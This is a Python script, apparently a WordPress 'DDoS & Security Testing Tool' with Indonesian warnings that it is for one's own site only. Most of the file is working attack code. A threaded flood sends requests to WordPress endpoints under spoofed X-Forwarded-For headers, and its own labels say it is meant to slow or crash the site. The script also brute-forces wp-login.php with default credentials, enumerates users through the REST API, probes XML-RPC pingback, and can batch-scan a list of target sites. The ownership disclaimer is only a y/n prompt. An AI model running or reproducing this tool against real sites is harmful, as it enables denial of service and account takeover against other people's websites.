#!/usr/bin/env python3
"""
WordPress DDoS & Security Testing Tool
UNTUK WEBSITE MILIK SENDIRI SAJA!
"""

import requests
import threading
import time
import json
import random
import sys
from datetime import datetime
from colorama import init, Fore, Style

# Initialize colorama
init(autoreset=True)

class WordPressTester:
    def __init__(self):
        self.results = {
            'target': '',
            'start_time': None,
            'end_time': None,
            'requests_sent': 0,
            'successful': 0,
            'failed': 0,
            'vulnerabilities': [],
            'server_status': 'unknown'
        }
        
        # Common WordPress endpoints
        self.endpoints = [
            '/',
            '/wp-login.php',
            '/wp-admin/',
            '/xmlrpc.php',
            '/wp-json/wp/v2/posts',
            '/wp-json/wp/v2/users',
            '/admin-ajax.php',
            '/feed/',
            '/wp-content/uploads/',
            '/?s=test',
            '/wp-cron.php',
            '/wp-load.php'
        ]
        
        # Common admin usernames
        self.usernames = ['admin', 'administrator', 'wordpress', 'wpadmin', 'superadmin']
        
        # Common passwords
        self.passwords = [
            'admin', 'admin123', 'password', '123456', 'wordpress',
            'qwerty', 'letmein', 'welcome', 'password123', 'admin@123'
        ]
    
    def print_banner(self):
        """Print banner"""
        print(f"""
{Fore.RED}
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   ╦ ╦╔═╗╦═╗╔═╗╔═╗╦═╗╔═╗╔╦╗  ╔╦╗╔═╗╔╦╗╔═╗╔╦╗╔═╗╔╗╔╔╦╗╔═╗     ║
║   ║║║╠═╣╠╦╝║ ║║╣ ╠╦╝╠═╣║║║   ║║╠═╣ ║ ╠═╣ ║ ║╣ ║║║ ║ ╚═╗     ║
║   ╚╩╝╩ ╩╩╚═╚═╝╚═╝╩╚═╩ ╩╩ ╩  ═╩╝╩ ╩ ╩ ╩ ╩ ╩ ╚═╝╝╚╝ ╩ ╚═╝     ║
║                                                              ║
║               FOR PERSONAL WEBSITE TESTING ONLY             ║
╚══════════════════════════════════════════════════════════════╝
{Style.RESET_ALL}
        """)
    
    def test_endpoint(self, url, endpoint):
        """Test single endpoint"""
        try:
            target_url = url.rstrip('/') + endpoint
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'X-Forwarded-For': f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}'
            }
            
            response = requests.get(target_url, headers=headers, timeout=5)
            self.results['requests_sent'] += 1
            
            if response.status_code == 200:
                self.results['successful'] += 1
                return True, response.status_code, len(response.content)
            else:
                self.results['failed'] += 1
                return False, response.status_code, 0
                
        except requests.exceptions.Timeout:
            self.results['failed'] += 1
            return False, 'timeout', 0
        except Exception as e:
            self.results['failed'] += 1
            return False, 'error', 0
    
    def test_login_bruteforce(self, url):
        """Test login page brute force"""
        print(f"{Fore.YELLOW}[*] Testing login page brute force...{Style.RESET_ALL}")
        
        login_url = url.rstrip('/') + '/wp-login.php'
        attempts = 0
        
        for username in self.usernames[:3]:  # Limit to 3 usernames
            for password in self.passwords[:3]:  # Limit to 3 passwords
                try:
                    data = {
                        'log': username,
                        'pwd': password,
                        'wp-submit': 'Log In'
                    }
                    
                    response = requests.post(login_url, data=data, timeout=5)
                    attempts += 1
                    
                    if 'dashboard' in response.text or 'wp-admin' in response.url:
                        self.results['vulnerabilities'].append({
                            'type': 'CRITICAL',
                            'issue': 'Weak Login Credentials',
                            'details': f'Username: {username}, Password: {password}',
                            'risk': 'HIGH'
                        })
                        print(f"{Fore.RED}[!] FOUND: Weak credentials - {username}:{password}{Style.RESET_ALL}")
                        break
                        
                except:
                    continue
        
        if attempts > 0:
            print(f"{Fore.GREEN}[+] Login test completed: {attempts} attempts{Style.RESET_ALL}")
    
    def test_xmlrpc(self, url):
        """Test XML-RPC vulnerability"""
        print(f"{Fore.YELLOW}[*] Testing XML-RPC...{Style.RESET_ALL}")
        
        xmlrpc_url = url.rstrip('/') + '/xmlrpc.php'
        
        try:
            # Test if XML-RPC is accessible
            response = requests.get(xmlrpc_url, timeout=5)
            
            if response.status_code == 200 and 'XML-RPC' in response.text:
                # Test pingback vulnerability
                xml_data = """<?xml version="1.0"?>
<methodCall>
<methodName>pingback.ping</methodName>
<params>
<param><value><string>http://test.com</string></value></param>
<param><value><string>http://target.com</string></value></param>
</params>
</methodCall>"""
                
                headers = {'Content-Type': 'application/xml'}
                response = requests.post(xmlrpc_url, data=xml_data, headers=headers, timeout=5)
                
                if response.status_code == 200:
                    self.results['vulnerabilities'].append({
                        'type': 'HIGH',
                        'issue': 'XML-RPC Pingback Enabled',
                        'details': 'Can be used for DDoS amplification',
                        'risk': 'HIGH'
                    })
                    print(f"{Fore.RED}[!] VULNERABLE: XML-RPC pingback enabled{Style.RESET_ALL}")
                else:
                    print(f"{Fore.GREEN}[+] XML-RPC seems protected{Style.RESET_ALL}")
            else:
                print(f"{Fore.GREEN}[+] XML-RPC not accessible or disabled{Style.RESET_ALL}")
                
        except Exception as e:
            print(f"{Fore.YELLOW}[*] XML-RPC test skipped: {e}{Style.RESET_ALL}")
    
    def test_rest_api(self, url):
        """Test REST API exposure"""
        print(f"{Fore.YELLOW}[*] Testing REST API...{Style.RESET_ALL}")
        
        api_urls = [
            '/wp-json/wp/v2/posts',
            '/wp-json/wp/v2/users',
            '/wp-json/'
        ]
        
        for api_url in api_urls:
            try:
                target = url.rstrip('/') + api_url
                response = requests.get(target, timeout=5)
                
                if response.status_code == 200:
                    data = response.json()
                    
                    if api_url.endswith('/users'):
                        if len(data) > 0:
                            self.results['vulnerabilities'].append({
                                'type': 'MEDIUM',
                                'issue': 'User Enumeration via REST API',
                                'details': f'Found {len(data)} users via API',
                                'risk': 'MEDIUM'
                            })
                            print(f"{Fore.YELLOW}[!] INFO: User enumeration possible{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.GREEN}[+] REST API {api_url} accessible{Style.RESET_ALL}")
                        
            except:
                continue
    
    def stress_test(self, url, duration=30, threads=10):
        """Simple stress test"""
        print(f"{Fore.RED}[*] Starting stress test ({duration} seconds)...{Style.RESET_ALL}")
        print(f"{Fore.RED}[!] This may slow down or crash your website!{Style.RESET_ALL}")
        
        stop_flag = False
        
        def attack_worker():
            while not stop_flag:
                endpoint = random.choice(self.endpoints)
                self.test_endpoint(url, endpoint)
                time.sleep(0.01)  # Small delay
        
        # Start worker threads
        worker_threads = []
        for i in range(threads):
            t = threading.Thread(target=attack_worker)
            t.daemon = True
            worker_threads.append(t)
            t.start()
        
        # Run for specified duration
        start_time = time.time()
        last_print = start_time
        
        while time.time() - start_time < duration:
            current_time = time.time()
            
            if current_time - last_print >= 5:  # Print every 5 seconds
                elapsed = current_time - start_time
                rps = self.results['requests_sent'] / elapsed if elapsed > 0 else 0
                print(f"{Fore.CYAN}[*] Progress: {elapsed:.0f}/{duration}s | Requests: {self.results['requests_sent']} | RPS: {rps:.1f}{Style.RESET_ALL}")
                last_print = current_time
            
            time.sleep(1)
        
        # Stop workers
        stop_flag = True
        time.sleep(2)
    
    def check_server_status(self, url):
        """Check if server is still responding"""
        print(f"{Fore.YELLOW}[*] Checking server status...{Style.RESET_ALL}")
        
        try:
            response = requests.get(url, timeout=10)
            
            if response.status_code == 200:
                response_time = response.elapsed.total_seconds()
                self.results['server_status'] = f'UP (response: {response_time:.2f}s)'
                print(f"{Fore.GREEN}[+] Server is UP - Response time: {response_time:.2f}s{Style.RESET_ALL}")
                
                # Check for slow response (possible DDoS effect)
                if response_time > 3:
                    print(f"{Fore.YELLOW}[!] Warning: Server response is slow ({response_time:.2f}s){Style.RESET_ALL}")
            else:
                self.results['server_status'] = f'HTTP {response.status_code}'
                print(f"{Fore.YELLOW}[!] Server responded with HTTP {response.status_code}{Style.RESET_ALL}")
                
        except requests.exceptions.Timeout:
            self.results['server_status'] = 'TIMEOUT (possibly down)'
            print(f"{Fore.RED}[!] Server timeout - May be down or overloaded{Style.RESET_ALL}")
        except Exception as e:
            self.results['server_status'] = f'ERROR: {str(e)[:50]}'
            print(f"{Fore.RED}[!] Error checking server: {e}{Style.RESET_ALL}")
    
    def generate_report(self):
        """Generate test report"""
        print(f"\n{Fore.GREEN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] TESTING COMPLETE{Style.RESET_ALL}")
        print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}")
        
        total_time = self.results['end_time'] - self.results['start_time']
        
        print(f"\n📊 SUMMARY:")
        print(f"  Target: {self.results['target']}")
        print(f"  Duration: {total_time:.1f} seconds")
        print(f"  Total requests: {self.results['requests_sent']}")
        print(f"  Successful: {self.results['successful']}")
        print(f"  Failed: {self.results['failed']}")
        print(f"  Server status: {self.results['server_status']}")
        
        rps = self.results['requests_sent'] / total_time if total_time > 0 else 0
        print(f"  Requests per second: {rps:.1f}")
        
        if self.results['vulnerabilities']:
            print(f"\n🔴 VULNERABILITIES FOUND ({len(self.results['vulnerabilities'])}):")
            for vuln in self.results['vulnerabilities']:
                color = Fore.RED if vuln['risk'] == 'HIGH' else Fore.YELLOW if vuln['risk'] == 'MEDIUM' else Fore.WHITE
                print(f"  {color}[{vuln['type']}] {vuln['issue']}{Style.RESET_ALL}")
                print(f"      Details: {vuln['details']}")
                print(f"      Risk: {vuln['risk']}")
        else:
            print(f"\n✅ No critical vulnerabilities found")
        
        print(f"\n💡 RECOMMENDATIONS:")
        recommendations = []
        
        # Check for specific issues
        has_xmlrpc = any('XML-RPC' in v['issue'] for v in self.results['vulnerabilities'])
        has_weak_login = any('Weak Login' in v['issue'] for v in self.results['vulnerabilities'])
        has_user_enum = any('User Enumeration' in v['issue'] for v in self.results['vulnerabilities'])
        
        if has_xmlrpc:
            recommendations.append("Disable XML-RPC in WordPress")
            recommendations.append("Add .htaccess rule to block xmlrpc.php")
        
        if has_weak_login:
            recommendations.append("Use strong passwords")
            recommendations.append("Install login limit plugin (e.g., Wordfence)")
            recommendations.append("Enable two-factor authentication")
        
        if has_user_enum:
            recommendations.append("Restrict REST API access")
            recommendations.append("Install security plugin")
        
        recommendations.append("Use caching plugin (WP Rocket, W3 Total Cache)")
        recommendations.append("Enable Cloudflare or similar protection")
        recommendations.append("Keep WordPress and plugins updated")
        
        for i, rec in enumerate(recommendations, 1):
            print(f"  {i}. {rec}")
        
        # Save report to file
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        report_filename = f'report_{timestamp}.txt'
        
        with open(report_filename, 'w') as f:
            f.write(f"WordPress Security Test Report\n")
            f.write(f"{'='*50}\n")
            f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Target: {self.results['target']}\n\n")
            f.write(f"Summary:\n")
            f.write(f"- Total requests: {self.results['requests_sent']}\n")
            f.write(f"- Duration: {total_time:.1f}s\n")
            f.write(f"- RPS: {rps:.1f}\n")
            f.write(f"- Server status: {self.results['server_status']}\n\n")
            
            if self.results['vulnerabilities']:
                f.write(f"Vulnerabilities Found:\n")
                for vuln in self.results['vulnerabilities']:
                    f.write(f"- [{vuln['type']}] {vuln['issue']}\n")
                    f.write(f"  Details: {vuln['details']}\n")
                    f.write(f"  Risk: {vuln['risk']}\n\n")
            
            f.write(f"Recommendations:\n")
            for rec in recommendations:
                f.write(f"- {rec}\n")
        
        print(f"\n📄 Report saved to: {report_filename}")
        print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}")
    
    def run_test(self, url, test_type='all'):
        """Run complete test"""
        self.print_banner()
        
        print(f"{Fore.RED}⚠️  PERINGATAN:{Style.RESET_ALL}")
        print("Tool ini HANYA untuk website MILIK SENDIRI!")
        print("Penggunaan ilegal dapat berakibat hukum!")
        print(f"{Fore.RED}{'='*60}{Style.RESET_ALL}\n")
        
        confirm = input(f"Test website: {url} ? (y/n): ").strip().lower()
        
        if confirm != 'y':
            print(f"{Fore.YELLOW}[*] Test dibatalkan{Style.RESET_ALL}")
            return
        
        self.results['target'] = url
        self.results['start_time'] = time.time()
        
        print(f"\n{Fore.GREEN}[+] Starting tests on: {url}{Style.RESET_ALL}")
        
        try:
            # Step 1: Initial server check
            self.check_server_status(url)
            time.sleep(2)
            
            # Step 2: Security tests
            if test_type in ['all', 'security']:
                print(f"\n{Fore.CYAN}[*] Running security tests...{Style.RESET_ALL}")
                self.test_login_bruteforce(url)
                time.sleep(1)
                self.test_xmlrpc(url)
                time.sleep(1)
                self.test_rest_api(url)
                time.sleep(1)
            
            # Step 3: Stress test
            if test_type in ['all', 'stress', 'ddos']:
                print(f"\n{Fore.RED}[*] Running stress test...{Style.RESET_ALL}")
                print(f"{Fore.RED}[!] Website mungkin menjadi lambat atau down!{Style.RESET_ALL}")
                
                duration = input("Durasi test (detik, default 30): ").strip()
                duration = int(duration) if duration.isdigit() else 30
                
                threads = input("Jumlah thread (default 10): ").strip()
                threads = int(threads) if threads.isdigit() else 10
                
                print(f"{Fore.RED}[!] Mulai stress test: {duration}s, {threads} threads{Style.RESET_ALL}")
                self.stress_test(url, duration=duration, threads=threads)
            
            # Step 4: Final server check
            print(f"\n{Fore.YELLOW}[*] Final server check...{Style.RESET_ALL}")
            self.check_server_status(url)
            
            # Complete
            self.results['end_time'] = time.time()
            self.generate_report()
            
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Test dihentikan oleh user{Style.RESET_ALL}")
            self.results['end_time'] = time.time()
            self.generate_report()
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")

def main():
    """Main function"""
    tester = WordPressTester()
    
    print("\n1. Test website saya")
    print("2. Test dari file target_list.txt")
    print("3. Keluar")
    
    choice = input("\nPilihan (1-3): ").strip()
    
    if choice == '1':
        url = input("Masukkan URL website WordPress Anda (contoh: https://websiteanda.com): ").strip()
        if not url.startswith('http'):
            url = 'https://' + url
        
        print("\nJenis test:")
        print("1. Security test saja")
        print("2. Stress test saja")
        print("3. Full test (security + stress)")
        
        test_choice = input("Pilihan (1-3): ").strip()
        
        if test_choice == '1':
            tester.run_test(url, test_type='security')
        elif test_choice == '2':
            tester.run_test(url, test_type='stress')
        elif test_choice == '3':
            tester.run_test(url, test_type='all')
        else:
            tester.run_test(url, test_type='all')
    
    elif choice == '2':
        try:
            with open('target_list.txt', 'r') as f:
                targets = [line.strip() for line in f if line.strip()]
            
            if not targets:
                print(f"{Fore.RED}[!] File target_list.txt kosong{Style.RESET_ALL}")
                return
            
            print(f"\n{Fore.YELLOW}[*] Found {len(targets)} targets:{Style.RESET_ALL}")
            for i, target in enumerate(targets, 1):
                print(f"  {i}. {target}")
            
            confirm = input("\nTest semua website? (y/n): ").strip().lower()
            
            if confirm == 'y':
                for target in targets:
                    print(f"\n{'='*60}")
                    print(f"{Fore.GREEN}[+] Testing: {target}{Style.RESET_ALL}")
                    tester = WordPressTester()  # New tester for each target
                    tester.run_test(target, test_type='security')
                    time.sleep(2)
        
        except FileNotFoundError:
            print(f"{Fore.RED}[!] File target_list.txt tidak ditemukan{Style.RESET_ALL}")
            print("Buat file target_list.txt dan isi dengan URL website Anda (satu per baris)")
    
    else:
        print(f"{Fore.YELLOW}[*] Keluar{Style.RESET_ALL}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Program dihentikan{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")
